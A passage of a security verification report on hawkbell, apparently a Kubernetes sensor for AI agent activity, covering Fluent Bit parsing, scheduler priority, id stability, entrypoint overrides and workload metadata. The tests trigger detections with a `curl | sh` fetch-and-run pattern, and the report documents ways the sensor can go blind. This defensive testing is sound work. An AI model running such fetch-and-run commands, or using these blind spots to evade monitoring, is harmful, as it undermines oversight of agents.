**Left open.** Two session-less agents of the same user and agent inside one container still share state, as on a host. The two-line NDJSON was run by hand, not added as a CLI test (cmd/hawkbell is not mine). Documentation sentences are under doc_changes.

**Repair (Y5, fixed).** New CLI test TestCLIDetectTwoContainers (no root needed): two agent.process.start records built at run time (same uid and agent, no session id, random container ids and pod uids, host e2e-node, the shape of the verifier's f04-two-starts.ndjson without its host names) through `hawkbell detect --no-host-rules --min-class signal --fail-on none --ndjson -`; one record alone must give HB-PROC-001/002/003, and the pair must give the same set for each container.

### kubelet-3: F02: deploy/fluent-bit/kubernetes.yaml parses none of the sensor's records (key_name: message, but the cri parser's key is log)

Severity: medium. Verdict: confirmed. Fix status: fixed.

**Claim.** deploy/fluent-bit/kubernetes.yaml:1-7 says the fragment "picks out the sensor's container log, strips the CRI framing and parses the record", and its rewrite_tag rule routes to hawkbell.&lt;kind>. docs/FLUENT-BIT.md:214-215 and the fragment's line 17 disclose only that it is untested on a cluster.

**Experiment.** Ran Fluent Bit 5.2.0 as a real DaemonSet in the cluster (hostPath /var/log read-only, tail DB on a hostPath as the fragment requires) with the fragment exactly as committed, plus two file outputs: one matching ^hawkbell\.(activity|detection|inventory|posture|health|summary)$ and one matching the input tag hawkbell.k8s. It read the real /var/log/containers file of the node sensor in namespace hawkbell. Repeated with `key_name: log`.

**Result.** As committed: 0 records routed to hawkbell.&lt;kind>; all 16 lines stayed on hawkbell.k8s as raw CRI envelopes with keys ['_p','log','stream','time'], the record sitting as a JSON string in `log`. The repository's kind-selecting outputs (splunk.yaml, sentinel.yaml, chronicle.yaml) would therefore receive nothing, and the `hawkbell.*` outputs would receive unparsed envelopes. With `key_name: log`: 13 of 13 stdout records were parsed and routed (2 health.heartbeat, 3 detection.finding, 8 detection.context); the sensor's 3 stderr log lines stayed on hawkbell.k8s.

**Root cause.** deploy/fluent-bit/kubernetes.yaml:43 `key_name: message` combined with line 30 `multiline.parser: cri`. Fluent Bit's built-in cri multiline parser emits time, stream, _p and log; `message` is the key of the classic regex parser named cri. The parser filter finds no key, `$kind` never exists, and the rewrite_tag rule never matches.

**Proposed fix (reviewer).** Change line 43 to `key_name: log`. Also drop or separately tag the sensor's stderr lines (for example a grep filter on `stream stdout` before the parser), since they would otherwise reach every `hawkbell.*` output as hawkbell.k8s records. Add a kind run of this fragment to the e2e suite; the script's DaemonSet can serve as its basis.

**Verdict.** confirmed

**Verifier evidence.** Re-ran f02-fluentbit-fragment-parses-nothing.sh (logs/f02.txt): Fluent Bit 5.2.0 as a DaemonSet reading the real /var/log/containers file of the node sensor. As committed: 0 records routed to hawkbell.&lt;kind>, 44 left on hawkbell.k8s with keys ['_p','log','stream','time'] and the record as a JSON string in `log`. With `key_name: log`: 41 of 41 stdout records routed (22 heartbeats, 10 findings, 8 context, 1 summary); the 3 stderr lines stay on hawkbell.k8s.

Without the cluster: the same image with `--network none` over a synthetic CRI file (stderr line, two stdout F lines, one P/F split record) gives 0 routed and 4 left as shipped, 3 routed and 1 left with the change (evidence/fb-out-shipped, evidence/fb-out-fixed).

Disclosure is "untested" only (deploy/fluent-bit/kubernetes.yaml:17, docs/FLUENT-BIT.md:214-215, deploy/fluent-bit/VERIFIED.md:515), not that it parses nothing. The kind-selecting outputs (outputs/splunk.yaml:8, sentinel.yaml:8, chronicle.yaml:7) would receive nothing; the `hawkbell.*` outputs would receive raw CRI envelopes.

**Root cause (verifier).** deploy/fluent-bit/kubernetes.yaml:43 `key_name: message` together with :30 `multiline.parser: cri`. Fluent Bit's built-in cri multiline parser emits time, stream, _p and log, so the parser filter finds no key, `$kind` never exists and the rewrite_tag rule at :46-48 never matches.

**Fix guidance (verifier).** Change deploy/fluent-bit/kubernetes.yaml:43 to `key_name: log`. Add a filter before the parser that keeps only `stream` stdout, so the daemon's own stderr log lines do not reach `hawkbell.*` outputs under the tag hawkbell.k8s.

Regression test: a case in test/e2e/fluentbit_test.go that runs Fluent Bit 5.2.0 with this fragment over a synthetic CRI-format file (stdout F lines, one P/F split record, one stderr line) and asserts every stdout record arrives parsed under hawkbell.&lt;kind> and nothing else does. No cluster is needed; my Docker run is exactly that. Then replace the "UNTESTED" header and the FLUENT-BIT.md line with what was run.

**Repair (F8, fixed).** deploy/fluent-bit/kubernetes.yaml rewritten: multiline.parser 'docker, cri' (both put the line in 'log' and join lines the runtime split), the stderr stream is dropped, the parser reads key 'log', records are tagged hawkbell.&lt;kind>, and a stdout line that is not a record goes to hawkbell.parse_error. Two more settings were needed once records were parsed, each from a measured failure: emitter_storage.type filesystem on the rewrite_tag filters (their emitter buffers in memory by default: 0 of 300 records read while the destination was down survived a SIGKILL), and no db.compare_filename (with the kubelet's symlinked /var/log/containers files it made Fluent Bit read the whole log again at every restart: 1,000 received for 500 written).

**Left open.** The fragment in its present form has not run in a cluster (at 1e07b36 on the real cluster: 0 of 16 routed; with only key_name corrected 13 of 13 and 41 of 41). Without db.compare_filename a log file whose inode number is reused by a new file while Fluent Bit is down would be read from the old offset: not run. CRI-O and kubelet log rotation were not run. Observation, not changed: hawkbell-inputs.yaml's parse_error rewrite_tag also has a memory-buffered emitter; only lines its parser could not read pass through it.

### kubelet-4: F05: no priorityClassName: after a rollout on a full node the sensor pod stays Pending and the node is unmonitored

Severity: medium. Verdict: confirmed. Fix status: fixed.

**Claim.** Implicit in deploy/kubernetes/daemonset.yaml ("one pod per node", rolling update, requests cpu 50m / memory 64Mi, no priorityClassName) and the README's "One pod per node runs hawkbell run": the sensor keeps running on every node across rollouts. A security DaemonSet is reasonably expected not to lose its slot to ordinary workloads.

**Experiment.** Started the sensor (shipped manifests plus the F01 fix). A tenant pod requested all remaining allocatable CPU (2900m) and a second tenant pod requesting 50m sat Pending. Ran `kubectl rollout restart ds/hawkbell-node-sensor`. Control: the same with `priorityClassName: system-node-critical` added.

**Result.** After the rollout the sensor pod is Pending ("0/1 nodes are available: 1 Insufficient cpu. preemption: ... No preemption victims found for incoming pod"). The waiting tenant pod is Running in the slot the old sensor freed. DaemonSet status: desired=1 ready=0 unavailable=1, with 0 hawkbell processes on the node. Control: the sensor is Running with priority 2000001000 and a tenant pod was preempted.

**Root cause.** deploy/kubernetes/daemonset.yaml:41-58 (pod spec) sets no priorityClassName, so the pod has priority 0 and cannot preempt. A DaemonSet rolling update with maxUnavailable deletes the old pod before creating the new one, and the scheduler hands the freed requests to an already-pending pod first.

**Proposed fix (reviewer).** Add `priorityClassName: system-node-critical` to the pod spec, or ship a dedicated high-value PriorityClass in the kustomization for clusters that restrict the system classes to kube-system. Note in the README that the only signal for a missing sensor is the DaemonSet's numberUnavailable and the absence of that node's heartbeats, and suggest an alert on both.

**Verdict.** confirmed

**Verifier evidence.** Re-ran f05-no-priority-class-node-goes-blind.sh (logs/f05.txt). The sensor pod has priority 0 and no priorityClassName. With the node's 2900m of unrequested CPU taken by a tenant pod and a second 50m tenant pod Pending, `kubectl rollout restart` left the new sensor pod Pending ("0/1 nodes are available: 1 Insufficient cpu ... No preemption victims found for incoming pod") while the waiting tenant pod went Running. DaemonSet status: desired=1 ready=0 unavailable=1. Control with `priorityClassName: system-node-critical`: sensor Running at priority 2000001000, a tenant pod Preempted.

This is standard scheduler behaviour, not an artefact. No document mentions a priority class; a grep for priorityClass/preempt across deploy/kubernetes, docs and the READMEs finds nothing. Any tenant who can create pods on a full node can take the sensor's slot at the next rollout or node boot, and the only signal is the DaemonSet's numberUnavailable and missing heartbeats. Several vendor charts also default to no priority class, so this is a hardening gap, not a contradicted claim.

**Root cause (verifier).** deploy/kubernetes/daemonset.yaml:41-58: the pod spec sets no priorityClassName, so the pod gets priority 0 and cannot preempt. A rolling update with maxUnavailable (daemonset.yaml:32-35) deletes the old pod first, and the scheduler gives the freed 50m to an already-pending pod.

**Fix guidance (verifier).** Add `priorityClassName: system-node-critical` under spec.template.spec in deploy/kubernetes/daemonset.yaml, after line 42.

Regression test: assert it in TestDaemonSet (packaging/packaging_test.go:820). A static check is enough; the scheduler behaviour is Kubernetes', and the control run showed the class works outside kube-system on 1.33.

Add a README table row: why the class is there; that clusters which limit the system classes by ResourceQuota (GKE, for one) need a quota in the namespace or a dedicated PriorityClass; and that a missing sensor shows only as numberUnavailable and absent heartbeats, so alert on both.

**Repair (F8, fixed).** deploy/kubernetes/daemonset.yaml sets priorityClassName: system-node-critical, with the reason in a comment; the README has a row for it (what was seen on the full node, that a ResourceQuota scoped to priority classes can refuse the class, to check numberUnavailable after apply).

**Left open.** The DaemonSet with this field has not been sent to an API server (not even a dry run). Clusters that restrict the system- classes outside kube-system were not tried; the README says so and names a PriorityClass of one's own as the alternative.

### kubelet-5: F03: in the DaemonSet, record ids and dedupe keys change on every pod replacement

Severity: low. Verdict: confirmed. Fix status: documented only.

**Claim.** docs/EVENTS.md:105 says the daemon keeps its key in &lt;data_dir>/checkpoints/identity.key, "created on first start, so ids hold across restarts (heartbeat counter identity.key_stored: 1)". internal/daemon/daemon.go:231-233 says "so that a restarted sensor gives the live processes it reports again the ids they had". deploy/fluent-bit/kubernetes.yaml:14-15 says "hawkbell record ids are deterministic, so a destination that deduplicates on id absorbs replays". The ConfigMap comment says only that state lives as long as the pod.

**Experiment.** The fake agent in another pod started a long-running `curl | sh` child against a fresh host address. Read the HB-EXEC-001 finding from the sensor's stdout, ran `kubectl rollout restart ds/hawkbell-node-sensor`, and read the finding the new pod wrote for the same still-running process. Separately killed the sensor with SIGKILL inside the same pod, so the emptyDir was kept.

**Result.** Rollout: same ts (2026-11-27T21:23:36.800000Z), same pid (16016), same rule, but id &lt;uuid> became &lt;uuid> and dedupe b8af68871d44cf73bd099f88 became 0e55788493f6e61cefa4b43b. The heartbeat reports identity.key_stored=1 before and after. The 24 h suppression state is lost too, so every live finding is re-emitted at each rollout as a new finding. Container restart in the same pod: the finding is re-emitted with the same id and dedupe, so the EVENTS.md claim holds only while the emptyDir survives.

**Root cause.** internal/engine/identity.go:198-203 puts the identity key at &lt;data_dir>/checkpoints/identity.key, and deploy/kubernetes/daemonset.yaml:142 makes data_dir an emptyDir that is replaced with the pod on image or ConfigMap change, rollout restart, drain or eviction. The rule engine's suppression state lives in the same directory.

**Proposed fix (reviewer).** Give the node sensor a key that outlives the pod: for example a Secret-mounted key file read by LoadOrCreateIdentityKey (or a config key such as identity_key_file), which keeps ids stable without a hostPath. State in the ConfigMap, the README and EVENTS.md that with an emptyDir every pod replacement re-reports live findings under new ids and resets suppression, and that identity.key_stored=1 does not mean the key survives a rollout.

**Verdict.** confirmed

**Verifier evidence.** Re-ran f03-ids-change-on-pod-replacement.sh (logs/f03.txt). Same ts 2026-11-27T23:35:08.500000Z, pid 35167 and rule HB-EXEC-001; before the rollout id &lt;uuid> and dedupe 35b3ae017d8d1714fdf57e46, after it id &lt;uuid> and dedupe 5ee176add46d0ff40418008f. identity.key_stored=1 before and after.

My control: SIGKILL of the sensor inside the same pod (restartCount 1, emptyDir kept) re-emitted the finding with the same id and dedupe and a new writer.

Partly disclosed, not accurately: deploy/kubernetes/configmap.yaml:14-15 and deploy/kubernetes/README.md:70 say the outbox, local ring and state database live as long as the pod. They do not name the identity key or the consequence. docs/EVENTS.md:105 says without qualification "ids hold across restarts".

One correction: the reviewer's "suppression state lives in the same directory" is wrong. The daemon's rule state is in memory; ExportSession/ImportSession are used only on rule reload (internal/engine/pipeline.go:313-314). The re-emission after my same-pod SIGKILL shows any restart re-reports live findings; only the new id and dedupe are specific to pod replacement.

**Root cause (verifier).** internal/engine/identity.go:198-203 puts the key at &lt;data_dir>/checkpoints/identity.key, and internal/daemon/daemon.go:231-237 loads or creates it at start. deploy/kubernetes/daemonset.yaml:141-143 makes data_dir an emptyDir that is replaced with the pod, so each new pod creates a new key, and every id and dedupe keyed by it changes (the process.exec argument digest, hence the finding id derived from the triggering record's dedupe).

**Fix guidance (verifier).** Document it; the behaviour follows from the deliberate choice of no hostPath.
- docs/EVENTS.md:105: qualify to "across restarts that keep the data directory".
- deploy/kubernetes/configmap.yaml:14-15 and README.md:70: name the identity key, and say every pod replacement (rollout, drain, eviction) re-reports findings for still-running agent processes under new id and dedupe, so a destination deduplicating on id does not absorb them, and that identity.key_stored=1 does not mean the key outlives the pod.

Optional code change: a config key such as identity_key_file, read from a Secret mount. If that is added, pin it with a unit test that LoadOrCreateIdentityKey accepts a read-only existing key file without trying to create one, and an e2e that two daemon starts on different empty data directories with the same key file give the same finding id. If it stays documentation-only, no test is needed.

**Repair (F8, documented only).** ConfigMap comment and README row: everything in the data directory, the key record ids are derived from included, lives as long as the pod; a new pod re-reports findings for still-running agent processes under a new id and dedupe; a container restart in the same pod keeps both; identity.key_stored: 1 does not mean the key outlives the pod. Recorded in VERIFIED.md with the verifier's correction (what was already reported is kept in memory only, so any restart re-emits live findings).

**Left open.** docs/EVENTS.md still says ids hold across restarts without the condition (doc_changes). A persistent key would need a hostPath or a Secret; that is a design decision, not made here.

### kubelet-6: F06: in-image hook mode is silently inert in any pod that sets `command:`

Severity: low. Verdict: confirmed. Fix status: documented only.

**Claim.** deploy/kubernetes/README.md:161 and following ("For images you build (devcontainers, agent images, CI images): the agents' hooks are registered at build time and a hawkbell daemon inside the container collects them"; "hawkbell-entrypoint.sh: starts hawkbell run next to the image's command"). VERIFIED.md tested it with docker run, where a command keeps the ENTRYPOINT. Nothing says that a Kubernetes `command:` replaces the ENTRYPOINT.

**Experiment.** Two pods from the same Dockerfile.example-layout image: ws-entrypoint (no command) and ws-command (`command: ["sleep","infinity"]`, which is how CI executors and workspace platforms run images). Piped a PreToolUse `curl | sh` payload through the registered managed hook command in each.

**Result.** ws-entrypoint: 1 daemon process, 51 stdout lines, 1 heartbeat, 1 detection.finding. ws-command: ready=true, 0 daemon processes, hook exit 0, 0 stdout lines (no heartbeat, no finding), and 1 hook event left in the spool that nothing reads.

**Root cause.** The daemon is started only by the image ENTRYPOINT (deploy/kubernetes/in-image/hawkbell-entrypoint.sh:22-26, Dockerfile.example ENTRYPOINT). A pod's `command:` replaces the ENTRYPOINT. The hook has no check that a daemon is consuming its spool and exits 0 either way.

**Proposed fix (reviewer).** Document it in README section 2 and Dockerfile.example: in Kubernetes use `args:` and not `command:`, or put the wrapper in the command explicitly. Point CI pods at `hawkbell ci exec` or `sources.hooks.detect_in_hook`. Optionally have the hook note a missing daemon (for example a stale daemon lock in the data directory) and report it to stderr or a counter the next daemon start reports.

**Verdict.** confirmed

**Verifier evidence.** Re-ran f06-inimage-command-override.sh (logs/f06.txt). Image ENTRYPOINT is hawkbell-entrypoint.sh, CMD is sleep infinity. ws-entrypoint: 1 daemon process, 51 stdout lines, 1 heartbeat, 1 finding. ws-command (`command: ["sleep","infinity"]`): ready=true, 0 daemon processes, hook exit 0 with nothing on stdout or stderr, 0 stdout lines, 1 event in /home/dev/.local/state/hawkbell/spool that nothing reads.

My control: a pod with `args: ["sleep","3600"]` only keeps the ENTRYPOINT and has 1 daemon process and 1 heartbeat.

The mechanism is standard Kubernetes behaviour, not a harness artefact. It is undisclosed: deploy/kubernetes/README.md:159-191 and Dockerfile.example describe the entrypoint wrapper and never say that a pod `command:` (or `docker run --entrypoint`) bypasses it. README.md:128 sets the project's own bar: "a quiet gap would read as clean".

**Root cause (verifier).** The daemon is started only by the image ENTRYPOINT (deploy/kubernetes/in-image/hawkbell-entrypoint.sh:22-26; Dockerfile.example's ENTRYPOINT line). A pod's `command:` replaces the ENTRYPOINT. `hawkbell hook` does not check that a daemon consumes its spool, so it falls back to the per-user spool and exits 0.

**Fix guidance (verifier).** Documentation only; the override is Kubernetes semantics. In deploy/kubernetes/README.md section 2 and Dockerfile.example, state that `command:` and `--entrypoint` replace the wrapper and leave hooks spooling with no daemon and an empty container log. Say to use `args:`, or to put the wrapper first in the command, or to use the daemonless paths for CI pods (`sources.hooks.detect_in_hook: true`, `hawkbell ci exec`). Optional hardening: let the hook report a missing daemon on stderr or in a counter the next daemon start emits. No regression test is needed for the doc change.

**Repair (F8, documented only).** README section 2, the wrapper's header and Dockerfile.example now say that a pod's command: (or docker run --entrypoint) replaces the wrapper, that the hooks then exit 0 into a spool nobody reads, and three ways out: args: only, the wrapper first in command:, or the daemonless paths (sources.hooks.detect_in_hook, hawkbell ci exec), which do not put records on stdout.

**Left open.** Nothing detects the inert case at run time: hawkbell hook does not check that a daemon reads its spool. That would be a change in the hook, not mine.

### kubelet-7: F07: findings name the workload only by container id and pod UID; "the log pipeline adds pod metadata" is the sensor's own pod

Severity: low. Verdict: disclosed. Fix status: documented only.

**Claim.** deploy/kubernetes/README.md:74 and daemonset.yaml:96-98: "host.id and host.name in records are the node's name; the log pipeline adds pod metadata". The README's "What it sees" lists container.id and container.runtime only. The limitation is implied but understated: the README never says a finding carries no pod name or namespace of the offending workload.

**Experiment.** Had the fake agent in pod hb-work/agent-ws run a `curl | sh` child and inspected every key of the resulting detection.finding on the node sensor's stdout, comparing against `kubectl get pod`. Checked on the node which identifiers a sensor with CAP_DAC_READ_SEARCH could read without the API.

**Result.** The record carries container.id (matches the pod's containerd id), container.runtime=containerd and container.pod_uid (matches metadata.uid), plus user.id=1000 with no name. No pod name or namespace appears anywhere in it, and a log agent's Kubernetes filter would add the hawkbell sensor pod's name and namespace, not the workload's. Once the workload pod is deleted the container id and pod UID no longer resolve through the API. /proc/&lt;pid>/root/etc/hostname of the workload reads `agent-ws` (the pod name).

**Root cause.** By design the sensor never talks to the API server (daemonset.yaml:16-17, automountServiceAccountToken false). internal/procmon/cgroup.go and internal/platform/container.go derive id, runtime and pod UID from /proc/&lt;pid>/cgroup only. The wording at README.md:74 reads as if workload pod metadata were added downstream.

**Proposed fix (reviewer).** Reword README.md:74 and the daemonset comment: the log pipeline adds the sensor pod's metadata; join container.pod_uid to pod name and namespace in the SIEM (kube-state-metrics or audit data) while the pod exists. List container.pod_uid under "What it sees". Optionally add a self-reported container.hostname read from the workload's UTS name or /etc/hostname (the pod name by default), labelled as tenant-controlled.

**Verdict.** disclosed

**Verifier evidence.** Inspected a real HB-EXEC-001 finding from the node sensor for the agent in hb-work/agent-ws (evidence/f07-finding.json). container = {id 431cd01d…, runtime containerd, pod_uid &lt;uuid>}, both matching `kubectl get pod`. user = {id 1000}. The strings "agent-ws", "hb-work" and "workspace" appear nowhere in the record. v01 check "NOT in the record: pod name or namespace" also held on my re-run.

The docs say what the record carries and never claim more: deploy/kubernetes/README.md:48-49 ("the container each one runs in (container.id, container.runtime, from /proc/&lt;pid>/cgroup)"), docs/EVENTS.md:666 (pod_uid, "from the cgroup path"), and daemonset.yaml:16-17 ("The sensor never talks to the API server"). deploy/kubernetes/README.md:74 and daemonset.yaml:96-98 ("the log pipeline adds pod metadata" / "adds the pod") are in the host-identity row and mean the sensor's own pod, but can be misread as the workload's.

**Root cause (verifier).** By design: internal/procmon/scan.go:133 fills the container from /proc/&lt;pid>/cgroup only (id, runtime, pod UID), and the pod holds no API token (daemonset.yaml:17, :43). Nothing on the node-sensor path resolves a pod name or namespace.

**Fix guidance (verifier).** Wording only. Reword deploy/kubernetes/README.md:74 and daemonset.yaml:96-98 to say the log pipeline adds the sensor pod's metadata, not the workload's. Add container.pod_uid to "What it sees" (README.md:44-52) with a note to join it to pod name and namespace in the SIEM while the pod exists. No code change or test.

**Repair (F8, documented only).** README: 'the log pipeline adds pod metadata' is replaced by the plain statement that such metadata is the sensor pod's; 'What it sees' now lists container.pod_uid and says a record names the workload by container.id, container.runtime and container.pod_uid only, with the join to make in the SIEM. Same wording in the DaemonSet comment and the Fluent Bit fragment header.

**Left open.** The join with a pod inventory was not run; the README says so.
